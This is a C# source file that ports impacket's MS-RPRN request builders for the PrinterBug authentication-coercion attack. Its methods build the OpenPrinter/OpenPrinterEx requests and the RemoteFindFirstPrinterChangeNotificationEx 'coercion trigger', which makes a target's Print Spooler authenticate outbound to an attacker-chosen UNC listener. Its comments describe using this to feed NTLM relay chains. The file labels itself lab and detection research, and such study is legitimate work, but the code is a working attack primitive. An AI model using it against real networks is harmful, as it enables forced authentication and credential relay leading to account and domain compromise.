namespace DotNetPacket.Protocols.Dcerpc;

/// <summary>
/// MS-RPRN (Print System Remote Protocol) request-body builders for the
/// <b>PrinterBug</b> authentication-coercion primitive (the printerbug.py flow).
/// Faithful port of the request side of impacket's <c>dcerpc.v5.rprn</c>
/// <c>hRpcOpenPrinter</c> / <c>hRpcOpenPrinterEx</c> /
/// <c>hRpcRemoteFindFirstPrinterChangeNotificationEx</c> helpers.
/// <para>
/// PrinterBug asks a target's Print Spooler (<c>\spoolss</c> named pipe,
/// MS-RPRN) to notify a client of printer changes, supplying an attacker-chosen
/// UNC path (<c>pszLocalMachine</c>) as the notification callback. The spooler
/// then authenticates <b>outbound</b> to that path — coercing the target into
/// authenticating to a listener. This is the classic unauthenticated-adjacent
/// coercion used to feed NTLM relay (<c>ntlmrelayx</c>) chains.
/// </para>
/// <para>
/// Lab/owner-authorised detection research only — same class of lab primitive as
/// the in-tree relay servers (<see cref="Smb2.Smb2RelayServer"/>,
/// <c>HttpRelayServer</c>). This builds only the NDR request bodies; a caller
/// drives them with <see cref="DcerpcPipe"/> over <c>\spoolss</c> at the opnum
/// named on each method. No evasion, no invented divergence beyond the repo-wide
/// <see cref="NdrWriter"/> sequential-referent + zero-fill-pad scheme (impacket
/// uses heap-derived referent ids and poison-byte pad fills; the wire structure
/// is identical — see the KAT in <c>RprnTests</c>).
/// </para>
/// </summary>
public static class Rprn
{
    /// <summary>
    /// MS-RPRN interface identity (<c>12345678-1234-ABCD-EF00-0123456789AB</c> v1.0),
    /// exposed over the <c>\spoolss</c> named pipe. Mirrors impacket
    /// <c>rprn.MSRPC_UUID_RPRN = uuidtup_to_bin(('12345678-1234-ABCD-EF00-0123456789AB','1.0'))</c>.
    /// </summary>
    public static readonly DcerpcInterface Interface =
        new("spoolss", new Guid("12345678-1234-abcd-ef00-0123456789ab"), 1, 0, "spoolss");

    // --- 2.2.3.1 Access Values (impacket rprn.py) ---
    /// <summary>SERVER_READ access right (default for RpcOpenPrinter[Ex] in printerbug).</summary>
    public const uint ServerRead = 0x00020002;
    /// <summary>SERVER_ALL_ACCESS access right.</summary>
    public const uint ServerAllAccess = 0x000F0003;
    /// <summary>PRINTER_ALL_ACCESS access right.</summary>
    public const uint PrinterAllAccess = 0x000F000C;

    // --- 2.2.3.6.1 Printer Change Flags for Use with a Printer Handle (impacket rprn.py) ---
    /// <summary>PRINTER_CHANGE_ADD_JOB (0x00000100) — the fdwFlags value printerbug uses to trigger the callback.</summary>
    public const uint PrinterChangeAddJob = 0x00000100;
    public const uint PrinterChangeSetPrinter = 0x00000002;
    public const uint PrinterChangeDeletePrinter = 0x00000004;
    public const uint PrinterChangePrinter = 0x000000FF;
    public const uint PrinterChangeJob = 0x0000FF00;
    public const uint PrinterChangeAll = 0x7777FFFF;

    /// <summary>RpcOpenPrinter opnum (MS-RPRN 3.1.4.2.2; impacket rprn.RpcOpenPrinter.opnum).</summary>
    public const ushort OpnumOpenPrinter = 1;

    /// <summary>RpcRemoteFindFirstPrinterChangeNotificationEx opnum (MS-RPRN 3.1.4.10.4; impacket rprn....opnum).</summary>
    public const ushort OpnumRemoteFindFirstPrinterChangeNotificationEx = 65;

    /// <summary>RpcOpenPrinterEx opnum (MS-RPRN 3.1.4.2.14; impacket rprn.RpcOpenPrinterEx.opnum).</summary>
    public const ushort OpnumOpenPrinterEx = 69;

    /// <summary>RpcClosePrinter opnum (MS-RPRN 3.1.4.2.9; impacket rprn.RpcClosePrinter.opnum) — tidy-up after coercion.</summary>
    public const ushort OpnumClosePrinter = 29;

    /// <summary>
    /// Builds the RpcOpenPrinter request body (opnum 1). Port of impacket
    /// <c>rprn.hRpcOpenPrinter</c> (and the <c>RpcOpenPrinter</c> NDRCALL): a
    /// <c>STRING_HANDLE</c> (<c>LPWSTR</c>, unique) printer name, a <c>pDatatype</c>
    /// <c>LPWSTR</c> (NULL), an empty <c>DEVMODE_CONTAINER</c> (cbBuf=0, pDevMode NULL),
    /// and the <c>AccessRequired</c> DWORD.
    /// <para>
    /// This is the first leg of the PrinterBug coercion: <paramref name="printerName"/> is
    /// the UNC/host name of the target print server (printerbug passes <c>\\TARGET</c>),
    /// opened with SERVER_READ. The returned handle feeds
    /// <see cref="BuildRemoteFindFirstPrinterChangeNotificationEx"/>. Lab/owner-authorised.
    /// </para>
    /// </summary>
    /// <param name="printerName">Target print server name, e.g. <c>\\TARGET</c> (no trailing NUL; appended automatically).</param>
    /// <param name="accessRequired">Requested access; defaults to <see cref="ServerRead"/> as printerbug does.</param>
    public static byte[] BuildOpenPrinter(string printerName, uint accessRequired = ServerRead)
    {
        var ndr = new NdrWriter();
        ndr.WriteUniqueString(printerName); // pPrinterName [in,string,unique] STRING_HANDLE (LPWSTR)
        ndr.WriteUniqueString(null);        // pDatatype    [in,string,unique] LPWSTR (NULL)
        ndr.WriteUInt32(0);                 // pDevModeContainer.cbBuf = 0
        ndr.WriteReferent(false);           // pDevModeContainer.pDevMode = NULL
        ndr.WriteUInt32(accessRequired);    // AccessRequired
        return ndr.ToArray();
    }

    /// <summary>
    /// Builds the RpcOpenPrinterEx request body (opnum 69). Port of impacket
    /// <c>rprn.hRpcOpenPrinterEx</c> (and the <c>RpcOpenPrinterEx</c> NDRCALL): the same
    /// first four members as <see cref="BuildOpenPrinter"/>, followed by an
    /// <c>SPLCLIENT_CONTAINER</c> carrying a level-1 <c>SPLCLIENT_INFO_1</c>
    /// (dwSize, pMachineName, pUserName, build/version DWORDs, wProcessorArchitecture).
    /// <para>
    /// Modern Windows print clients coerce via RpcOpenPrinterEx (impacket's
    /// <c>hRpcOpenPrinterEx</c> requires a non-NULL <c>pClientInfo</c>); the embedded
    /// <c>pMachineName</c>/<c>pUserName</c> string pointees are NDR-<i>deferred</i> to after
    /// the struct, matching the wire. Lab/owner-authorised coercion first leg.
    /// </para>
    /// </summary>
    /// <param name="printerName">Target print server name, e.g. <c>\\TARGET</c> (NUL appended automatically).</param>
    /// <param name="clientMachineName">SPLCLIENT_INFO_1.pMachineName, e.g. <c>\\LABHOST</c>.</param>
    /// <param name="clientUserName">SPLCLIENT_INFO_1.pUserName, e.g. <c>labuser</c>.</param>
    /// <param name="accessRequired">Requested access; defaults to <see cref="ServerRead"/>.</param>
    /// <param name="dwSize">SPLCLIENT_INFO_1.dwSize (bytes); impacket/Windows pass the struct size, 28 here.</param>
    public static byte[] BuildOpenPrinterEx(
        string printerName,
        string clientMachineName,
        string clientUserName,
        uint accessRequired = ServerRead,
        uint dwSize = 28)
    {
        var ndr = new NdrWriter();
        ndr.WriteUniqueString(printerName); // pPrinterName [in,string,unique] STRING_HANDLE (top-level, inline pointee)
        ndr.WriteUniqueString(null);        // pDatatype NULL
        ndr.WriteUInt32(0);                 // pDevModeContainer.cbBuf = 0
        ndr.WriteReferent(false);           // pDevModeContainer.pDevMode = NULL
        ndr.WriteUInt32(accessRequired);    // AccessRequired

        // SPLCLIENT_CONTAINER (by value): Level + CLIENT_INFO_UNION(tag=1 -> PSPLCLIENT_INFO_1)
        ndr.WriteUInt32(1);                 // Level = 1
        ndr.WriteUInt32(1);                 // union tag = 1
        ndr.WriteReferent(true);            // pClientInfo1 referent (PSPLCLIENT_INFO_1)

        // SPLCLIENT_INFO_1: the two string members' referents sit inline here; their
        // pointees are deferred to after wProcessorArchitecture (NDR embedded-pointer rule).
        ndr.WriteUInt32(dwSize);            // dwSize
        ndr.WriteReferent(true);            // pMachineName referent (deferred pointee)
        ndr.WriteReferent(true);            // pUserName referent (deferred pointee)
        ndr.WriteUInt32(0);                 // dwBuildNum
        ndr.WriteUInt32(0);                 // dwMajorVersion
        ndr.WriteUInt32(0);                 // dwMinorVersion
        ndr.WriteUInt16(0);                 // wProcessorArchitecture (USHORT)

        // deferred string pointees, in referent order (each conformant-varying, NUL-terminated)
        ndr.WriteConformantVaryingString(clientMachineName); // leading Align(4) supplies the post-USHORT pad
        ndr.WriteConformantVaryingString(clientUserName);
        return ndr.ToArray();
    }

    /// <summary>
    /// Builds the RpcRemoteFindFirstPrinterChangeNotificationEx request body (opnum 65).
    /// Port of impacket <c>rprn.hRpcRemoteFindFirstPrinterChangeNotificationEx</c> (and the
    /// <c>RpcRemoteFindFirstPrinterChangeNotificationEx</c> NDRCALL): the printer
    /// <c>PRINTER_HANDLE</c> (20-byte context handle), <c>fdwFlags</c>, <c>fdwOptions</c>,
    /// the <c>pszLocalMachine</c> <c>LPWSTR</c> callback path, <c>dwPrinterLocal</c>, and the
    /// <c>pOptions</c> <c>RPC_V2_NOTIFY_OPTIONS</c> pointer.
    /// <para>
    /// <b>This is the PrinterBug coercion trigger.</b> <paramref name="localMachine"/> is the
    /// attacker-chosen UNC callback (printerbug passes <c>\\LISTENER</c>): the target spooler
    /// authenticates outbound to it. printerbug sends <c>fdwFlags = PRINTER_CHANGE_ADD_JOB</c>,
    /// <c>fdwOptions = 0</c>, <c>dwPrinterLocal = 0</c>, <c>pOptions = NULL</c>
    /// (pass <paramref name="options"/> = null). Lab/owner-authorised detection research only.
    /// </para>
    /// </summary>
    /// <param name="printerHandle">The 20-byte handle returned by RpcOpenPrinter[Ex].</param>
    /// <param name="fdwFlags">Change-notification flags; printerbug uses <see cref="PrinterChangeAddJob"/>.</param>
    /// <param name="localMachine">Callback UNC path, e.g. <c>\\LISTENER</c> (NUL appended automatically).</param>
    /// <param name="fdwOptions">Printer category; printerbug uses 0.</param>
    /// <param name="printerLocal">dwPrinterLocal correlation value; printerbug uses 0.</param>
    /// <param name="options">RPC_V2_NOTIFY_OPTIONS, or null for the NULL pOptions printerbug path.</param>
    public static byte[] BuildRemoteFindFirstPrinterChangeNotificationEx(
        byte[] printerHandle,
        uint fdwFlags,
        string localMachine,
        uint fdwOptions = 0,
        uint printerLocal = 0,
        RpcV2NotifyOptions? options = null)
    {
        var ndr = new NdrWriter();
        ndr.WriteContextHandle(printerHandle); // hPrinter PRINTER_HANDLE (20 bytes)
        ndr.WriteUInt32(fdwFlags);             // fdwFlags
        ndr.WriteUInt32(fdwOptions);           // fdwOptions
        ndr.WriteUniqueString(localMachine);   // pszLocalMachine [in,string,unique] LPWSTR (top-level, inline pointee)
        ndr.WriteUInt32(printerLocal);         // dwPrinterLocal
        WriteNotifyOptions(ndr, options);      // pOptions PRPC_V2_NOTIFY_OPTIONS
        return ndr.ToArray();
    }

    /// <summary>
    /// Writes the <c>pOptions</c> <c>PRPC_V2_NOTIFY_OPTIONS</c> pointer: NULL referent when
    /// <paramref name="options"/> is null (the printerbug path), else the
    /// <c>RPC_V2_NOTIFY_OPTIONS</c> struct (Version, Reserved, Count, pTypes) and its single
    /// deferred <c>RPC_V2_NOTIFY_OPTIONS_TYPE</c> pointee with the <c>pFields</c> conformant
    /// USHORT array. Byte-faithful to impacket, whose
    /// <c>PRPC_V2_NOTIFY_OPTIONS_TYPE_ARRAY</c> models <c>pTypes</c> as a pointer to a
    /// <i>single</i> type struct (one notify-options type per call).
    /// </summary>
    private static void WriteNotifyOptions(NdrWriter ndr, RpcV2NotifyOptions? options)
    {
        if (options is null)
        {
            ndr.WriteReferent(false); // pOptions = NULL
            return;
        }

        ndr.WriteReferent(true);                   // pOptions referent
        ndr.WriteUInt32(options.Version);          // RPC_V2_NOTIFY_OPTIONS.Version
        ndr.WriteUInt32(options.Reserved);         // Reserved
        ndr.WriteUInt32(1);                        // Count (impacket models a single pTypes struct)
        ndr.WriteReferent(true);                   // pTypes referent (PRPC_V2_NOTIFY_OPTIONS_TYPE_ARRAY)

        // RPC_V2_NOTIFY_OPTIONS_TYPE (pointee): Type, Reserved0 (USHORTs), Reserved1, Reserved2, Count (DWORDs), pFields.
        ndr.WriteUInt16(options.Type);             // Type
        ndr.WriteUInt16(options.Reserved0);        // Reserved0
        ndr.WriteUInt32(options.Reserved1);        // Reserved1
        ndr.WriteUInt32(options.Reserved2);        // Reserved2
        ndr.WriteUInt32((uint)options.Fields.Length); // Count
        ndr.WriteReferent(true);                   // pFields referent (PUSHORT_ARRAY)

        // pFields USHORT_ARRAY: conformant array of <H (MaxCount then the 16-bit field ids).
        ndr.WriteUInt32((uint)options.Fields.Length); // MaxCount
        foreach (ushort field in options.Fields)
        {
            ndr.WriteUInt16(field);
        }
    }

    /// <summary>
    /// A single <c>RPC_V2_NOTIFY_OPTIONS</c> / <c>RPC_V2_NOTIFY_OPTIONS_TYPE</c> pair, modelling
    /// impacket's one-type-per-call shape (MS-RPRN 2.2.1.13.1 / 2.2.1.13.2). Optional; the
    /// PrinterBug trigger itself sends <c>pOptions = NULL</c>.
    /// </summary>
    public sealed class RpcV2NotifyOptions
    {
        /// <summary>RPC_V2_NOTIFY_OPTIONS.Version (MS-RPRN: 2).</summary>
        public uint Version { get; init; } = 2;
        /// <summary>RPC_V2_NOTIFY_OPTIONS.Reserved.</summary>
        public uint Reserved { get; init; }
        /// <summary>RPC_V2_NOTIFY_OPTIONS_TYPE.Type (PRINTER_NOTIFY_TYPE / JOB_NOTIFY_TYPE).</summary>
        public ushort Type { get; init; }
        /// <summary>RPC_V2_NOTIFY_OPTIONS_TYPE.Reserved0.</summary>
        public ushort Reserved0 { get; init; }
        /// <summary>RPC_V2_NOTIFY_OPTIONS_TYPE.Reserved1.</summary>
        public uint Reserved1 { get; init; }
        /// <summary>RPC_V2_NOTIFY_OPTIONS_TYPE.Reserved2.</summary>
        public uint Reserved2 { get; init; }
        /// <summary>The pFields field-id array (RPC_V2_NOTIFY_OPTIONS_TYPE.Count = length).</summary>
        public ushort[] Fields { get; init; } = Array.Empty<ushort>();
    }
}
